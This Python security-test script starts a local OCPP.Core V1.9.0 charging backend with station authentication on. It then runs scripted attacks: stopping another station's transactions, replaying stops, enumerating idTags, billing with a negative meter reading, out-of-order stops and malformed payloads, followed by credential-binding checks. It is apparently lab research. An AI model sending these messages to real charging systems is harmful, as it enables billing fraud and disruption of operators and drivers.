"""OCPP.Core V1.9.0 AUTH-ON retest (security profile 1: HTTP Basic Auth).

Localhost only, hard $0. Adapts lab/run_ocpp_core.py: enables
RequireChargePointAuthentication, seeds per-station Username/Password
(username = chargePointId, per OCPP profile 1), then runs the six
ws_attacks-equivalent attacks under two attacker models:

  (a) no_credentials   -- attacker claims STATION-B, sends no Authorization
  (b) insider_station_b-- attacker is STATION-B with its own valid credentials,
                          attacking STATION-A's transactions / the CSMS

Victim STATION-A always connects with its own valid credentials to set up
transactions. Extra identity-binding checks (wrong password, no-creds
claiming STATION-A, STATION-B credentials on the STATION-A path) run last.

chargefuzz.transport.OCPPClient has no auth-header support, so this script
carries a minimal OCPP 1.6J WS client (websockets + Authorization header).
Attack payloads replicate chargefuzz/ws_attacks.py; where the original used
STATION-A itself as the actor (replay/enumeration/billing/out-of-order/
malformed), the attacker connection is the actor here, so the test measures
what each attacker model can do. Billing: attacker starts its *own*
transaction (TAG-A) and stops it with meterStop=-5000.

On exit: server killed, appsettings.json restored byte-for-byte, seeded
Username/Password restored to their pre-run values. Transaction rows created
by the run are kept as DB evidence (ids printed) -- same as the auth-off run.
Run: .venv/bin/python lab/run_ocpp_core_auth.py
"""
import asyncio
import base64
import json
import os
import re
import socket
import sqlite3
import subprocess
import sys
import time
from uuid import uuid4

import websockets

HOME = os.path.expanduser("~")
APP = os.path.join(HOME, "workspace/tools/ocpp-core/app")
SERVER_DIR = os.path.join(APP, "OCPP.Core.Server")
SETTINGS = os.path.join(SERVER_DIR, "appsettings.json")
DB = os.path.join(APP, "SQLite/OCPP.Core.sqlite")
DOTNET = os.path.join(HOME, "workspace/tools/dotnet10/dotnet")
PORT = 18081
URL = f"ws://127.0.0.1:{PORT}/OCPP"
PASSWORDS = {"STATION-A": "lab-pass-A-0123456789", "STATION-B": "lab-pass-B-9876543210"}
_ts_counter = [0]
def next_ts():
    _ts_counter[0] += 1
    m = _ts_counter[0]
    return f"2026-12-22T{12 + m // 60:02d}:{m % 60:02d}:00Z"  # unique per message: server dedups same-ts starts


def accepted(resp):
    return isinstance(resp, list) and bool(resp) and resp[0] == 3


def status_of(resp):
    try:
        return resp[2].get("status") or resp[2].get("idTagInfo", {}).get("status")
    except Exception:
        return None


class Client:
    """Minimal OCPP 1.6J client with optional Basic Auth on WS upgrade."""

    def __init__(self, ws, station_id):
        self.ws = ws
        self.station_id = station_id

    @classmethod
    async def connect(cls, station_id, username=None, password=None):
        headers = {}
        if username is not None:
            token = base64.b64encode(f"{username}:{password}".encode()).decode()
            headers["Authorization"] = f"Basic {token}"
        ws = await websockets.connect(
            f"{URL}/{station_id}", subprotocols=["ocpp1.6"],
            additional_headers=headers or None, proxy=None, open_timeout=5)
        return cls(ws, station_id)

    async def call(self, action, payload, timeout=5.0):
        msg_id = uuid4().hex
        await self.ws.send(json.dumps([2, msg_id, action, payload]))

        async def listen():
            async for raw in self.ws:
                try:
                    data = json.loads(raw)
                except json.JSONDecodeError:
                    continue
                if isinstance(data, list) and len(data) >= 2 and data[1] == msg_id:
                    return data
        return await asyncio.wait_for(listen(), timeout=timeout)

    async def close(self):
        try:
            await self.ws.close()
        except Exception:
            pass


async def try_connect(station_id, username=None, password=None):
    """Return (client_or_None, error_description_or_None)."""
    try:
        return await Client.connect(station_id, username, password), None
    except Exception as e:  # handshake rejection (401/403/...), refused, timeout
        code = getattr(getattr(e, "response", None), "status_code", None)
        return None, f"{type(e).__name__}" + (f" HTTP {code}" if code else f": {e}")


async def boot(client):
    return await client.call("BootNotification",
                             {"chargePointVendor": "ChargeFuzz", "chargePointModel": "Lab-1"})


async def start_tx(victim, connector):
    r = await victim.call("StartTransaction",
                          {"connectorId": connector, "idTag": "TAG-A",
                           "meterStart": 0, "timestamp": next_ts()})
    return (r[2].get("transactionId") if accepted(r) else None), r


async def run_suite(model, attacker_creds):
    """attacker_creds: None (no Authorization) or (username, password)."""
    results = []

    async def attacker():
        if attacker_creds is None:
            return await try_connect("STATION-B")
        return await try_connect("STATION-B", *attacker_creds)

    victim, err = await try_connect("STATION-A", "STATION-A", PASSWORDS["STATION-A"])
    if victim is None:
        return [{"attack": "victim_setup", "succeeded": False,
                 "detail": f"legit STATION-A could not connect: {err}"}]
    await boot(victim)

    # 1. cross-station stop: A starts, attacker (as B) stops A's tx
    tx, _ = await start_tx(victim, 1)
    atk, err = await attacker()
    if atk is None:
        cleanup = await victim.call("StopTransaction",
                                    {"transactionId": tx, "meterStop": 222,
                                     "timestamp": next_ts()})
        results.append({"attack": "cross_station_stop", "succeeded": False,
                        "detail": f"tx={tx} attacker connect rejected: {err}; "
                                  f"victim_cleanup_meterStop=222 resp={cleanup}"})
    else:
        await boot(atk)
        r = await atk.call("StopTransaction", {"transactionId": tx, "meterStop": 111,
                                               "timestamp": next_ts()})
        # victim cleanup with a distinct meter: DB MeterStop 0.222 (not 0.111)
        # proves the attacker's stop was not persisted
        cleanup = await victim.call("StopTransaction",
                                    {"transactionId": tx, "meterStop": 222,
                                     "timestamp": next_ts()})
        results.append({"attack": "cross_station_stop",
                        "succeeded": accepted(r) and status_of(r) == "Accepted",
                        "detail": f"tx={tx} attacker_meterStop=111 stop_resp={r} "
                                  f"victim_cleanup_meterStop=222 resp={cleanup}"})
        await atk.close()

    # 2. replay stop: A starts + legitimately stops, attacker replays the stop
    tx, _ = await start_tx(victim, 2)
    if tx:
        await victim.call("StopTransaction", {"transactionId": tx, "meterStop": 100,
                                              "timestamp": next_ts()})
    atk, err = await attacker()
    if atk is None:
        results.append({"attack": "replay_stop", "succeeded": False,
                        "detail": f"tx={tx} attacker connect rejected: {err}"})
    else:
        await boot(atk)
        r = await atk.call("StopTransaction", {"transactionId": tx, "meterStop": 999,
                                               "timestamp": next_ts()})
        results.append({"attack": "replay_stop",
                        "succeeded": accepted(r) and status_of(r) == "Accepted",
                        "detail": f"tx={tx} replay_resp={r}"})
        await atk.close()

    # 3. idTag enumeration: 20 guessed tags
    atk, err = await attacker()
    if atk is None:
        results.append({"attack": "idtag_enumeration", "succeeded": False,
                        "detail": f"attacker connect rejected: {err}"})
    else:
        await boot(atk)
        hits = 0
        for i in range(1, 21):
            rr = await atk.call("Authorize", {"idTag": f"TAG-{i:04d}"})
            if accepted(rr) and status_of(rr) == "Accepted":
                hits += 1
        results.append({"attack": "idtag_enumeration", "succeeded": hits > 0,
                        "detail": f"{hits}/20 guessed tags Accepted"})
        await atk.close()

    # 4. billing manipulation: attacker starts own tx, stops meterStop=-5000
    atk, err = await attacker()
    if atk is None:
        results.append({"attack": "billing_manipulation", "succeeded": False,
                        "detail": f"attacker connect rejected: {err}"})
    else:
        await boot(atk)
        r = await atk.call("StartTransaction",
                           {"connectorId": 1, "idTag": "TAG-A", "meterStart": 1000,
                            "timestamp": next_ts()})
        tx2 = r[2].get("transactionId") if accepted(r) else None
        r4 = await atk.call("StopTransaction", {"transactionId": tx2, "meterStop": -5000,
                                                "timestamp": next_ts()}) if tx2 else None
        results.append({"attack": "billing_manipulation",
                        "succeeded": bool(r4 and accepted(r4)
                                          and status_of(r4) == "Accepted"),
                        "detail": f"own_tx={tx2} meterStop=-5000 resp={r4}"})
        await atk.close()

    # 5. out-of-order stop: transactionId never started
    atk, err = await attacker()
    if atk is None:
        results.append({"attack": "out_of_order_stop", "succeeded": False,
                        "detail": f"attacker connect rejected: {err}"})
    else:
        await boot(atk)
        r = await atk.call("StopTransaction", {"transactionId": 424242, "meterStop": 10,
                                               "timestamp": next_ts()})
        results.append({"attack": "out_of_order_stop",
                        "succeeded": accepted(r) and status_of(r) == "Accepted",
                        "detail": f"resp={r}"})
        await atk.close()

    # 6. malformed payload: transactionId as object
    atk, err = await attacker()
    if atk is None:
        results.append({"attack": "malformed_payload", "succeeded": False,
                        "detail": f"attacker connect rejected: {err}"})
    else:
        await boot(atk)
        try:
            r = await atk.call("StopTransaction",
                               {"transactionId": {"bad": "dict"}, "meterStop": 10,
                                "timestamp": next_ts()})
            results.append({"attack": "malformed_payload", "succeeded": accepted(r),
                            "detail": f"resp={r}"})
        except Exception as e:
            results.append({"attack": "malformed_payload", "succeeded": True,
                            "detail": f"connection died: {type(e).__name__}: {e}"})
        await atk.close()

    await victim.close()
    return results


async def sanity_and_binding():
    checks = []
    # legit A and B with correct credentials
    for sid in ("STATION-A", "STATION-B"):
        c, err = await try_connect(sid, sid, PASSWORDS[sid])
        if c is None:
            checks.append({"check": f"legit_{sid}", "connected": False, "detail": err})
        else:
            r = await boot(c)
            checks.append({"check": f"legit_{sid}", "connected": True,
                           "detail": f"boot_status={status_of(r)}"})
            await c.close()
    # wrong password
    c, err = await try_connect("STATION-B", "STATION-B", "wrong-password")
    checks.append({"check": "wrong_password_STATION-B", "connected": c is not None,
                   "detail": err or "CONNECTED (bad)"})
    if c:
        await c.close()
    # no credentials claiming STATION-A (impersonation)
    c, err = await try_connect("STATION-A")
    checks.append({"check": "no_creds_claiming_STATION-A", "connected": c is not None,
                   "detail": err or "CONNECTED (bad)"})
    if c:
        await c.close()
    # STATION-B's valid credentials on the STATION-A path (identity binding)
    c, err = await try_connect("STATION-A", "STATION-B", PASSWORDS["STATION-B"])
    if c is None:
        checks.append({"check": "B_creds_on_A_path", "connected": False, "detail": err})
    else:
        r = await boot(c)
        checks.append({"check": "B_creds_on_A_path", "connected": True,
                       "detail": f"CONNECTED, boot_status={status_of(r)}"})
        await c.close()
    # username STATION-A with STATION-B's password
    c, err = await try_connect("STATION-A", "STATION-A", PASSWORDS["STATION-B"])
    checks.append({"check": "A_username_B_password", "connected": c is not None,
                   "detail": err or "CONNECTED (bad)"})
    if c:
        await c.close()
    return checks


async def run_all():
    out = {}
    out["sanity"] = await sanity_and_binding()
    out["no_credentials"] = await run_suite("no_credentials", None)
    out["insider_station_b"] = await run_suite(
        "insider_station_b", ("STATION-B", PASSWORDS["STATION-B"]))
    return out


def patch_config(original):
    text = original
    text = re.sub(r'//"SQLite": "[^"]*"',
                  '"SQLite": "Filename=../SQLite/OCPP.Core.sqlite;"', text)
    text = text.replace('"Url": "http://0.0.0.0:8081"', f'"Url": "http://127.0.0.1:{PORT}"')
    text = text.replace('"Url": "https://localhost:8091"', '"Url": "https://127.0.0.1:18091"')
    text, n = re.subn(r'"RequireChargePointAuthentication":\s*false',
                      '"RequireChargePointAuthentication": true', text)
    assert n == 1, "RequireChargePointAuthentication key not found/false"
    open(SETTINGS, "w").write(text)


def seed():
    con = sqlite3.connect(DB)
    prior = {row[0]: (row[1], row[2]) for row in con.execute(
        "SELECT ChargePointId, Username, Password FROM ChargePoint "
        "WHERE ChargePointId IN ('STATION-A','STATION-B')")}
    max_tx = con.execute("SELECT COALESCE(MAX(TransactionId),0) FROM Transactions").fetchone()[0]
    for cp, pw in PASSWORDS.items():
        con.execute("INSERT OR IGNORE INTO ChargePoint (ChargePointId, Name) VALUES (?, ?)",
                    (cp, cp))
        con.execute("UPDATE ChargePoint SET Username=?, Password=? WHERE ChargePointId=?",
                    (cp, pw, cp))
    con.execute("INSERT OR IGNORE INTO ChargeTags (TagId, TagName, Blocked) "
                "VALUES ('TAG-A', 'lab tag', 0)")
    con.commit()
    con.close()
    return prior, max_tx


def restore(prior):
    con = sqlite3.connect(DB)
    for cp, (user, pw) in prior.items():
        con.execute("UPDATE ChargePoint SET Username=?, Password=? WHERE ChargePointId=?",
                    (user, pw, cp))
    con.commit()
    con.close()


def db_evidence(max_tx_before):
    con = sqlite3.connect(DB)
    txs = con.execute(
        "SELECT TransactionId, ChargePointId, ConnectorId, StartTagId, MeterStart, "
        "MeterStop, StopTagId FROM Transactions WHERE TransactionId > ? "
        "ORDER BY TransactionId", (max_tx_before,)).fetchall()
    pw_state = {}
    for cp, pw in con.execute("SELECT ChargePointId, Password FROM ChargePoint "
                              "WHERE ChargePointId IN ('STATION-A','STATION-B')"):
        pw_state[cp] = {"stored_len": len(pw) if pw else 0,
                        "still_plaintext": pw == PASSWORDS.get(cp)}
    con.close()
    return {"new_transactions": txs, "password_storage_after_login": pw_state}


def wait_port(timeout=60):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            with socket.create_connection(("127.0.0.1", PORT), timeout=2):
                return True
        except OSError:
            time.sleep(0.5)
    return False


def main():
    original_settings = open(SETTINGS).read()
    prior, max_tx = seed()
    proc = None
    log = open("/tmp/ocpp-core-auth-server.log", "w")
    try:
        patch_config(original_settings)
        env = dict(os.environ, DOTNET_CLI_TELEMETRY_OPTOUT="1",
                   ASPNETCORE_ENVIRONMENT="Production")
        proc = subprocess.Popen([DOTNET, "OCPP.Core.Server.dll"], cwd=SERVER_DIR,
                                stdout=log, stderr=subprocess.STDOUT, env=env)
        if not wait_port():
            log.flush()
            print(json.dumps({"error": "server did not open port",
                              "log_tail": open("/tmp/ocpp-core-auth-server.log").read()[-2000:]}))
            return 1
        time.sleep(2)
        results = asyncio.run(run_all())
        print(json.dumps({"target": "OCPP.Core V1.9.0",
                          "config": "RequireChargePointAuthentication=true",
                          "url": URL, "results": results,
                          "db": db_evidence(max_tx)}, indent=2, default=str))
        return 0
    finally:
        if proc is not None:
            proc.terminate()
            try:
                proc.wait(timeout=10)
            except subprocess.TimeoutExpired:
                proc.kill()
        log.close()
        open(SETTINGS, "w").write(original_settings)  # byte-for-byte restore
        restore(prior)


if __name__ == "__main__":
    raise SystemExit(main())
